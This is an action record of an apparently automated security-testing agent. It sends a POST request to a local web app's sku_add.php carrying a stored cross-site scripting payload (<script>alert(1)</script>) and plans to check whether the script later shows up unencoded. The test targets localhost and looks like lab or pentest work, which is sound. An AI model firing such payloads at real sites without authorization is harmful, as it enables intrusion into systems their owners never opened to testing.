# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 302 returned; check if sku_system.php later shows unencoded script tag","directly_call_identifier":"test_stored_xss_sku_add_script","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"sku=\u003cscript\u003ealert(1)\u003c/script\u003e\u0026name=test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"}}
```

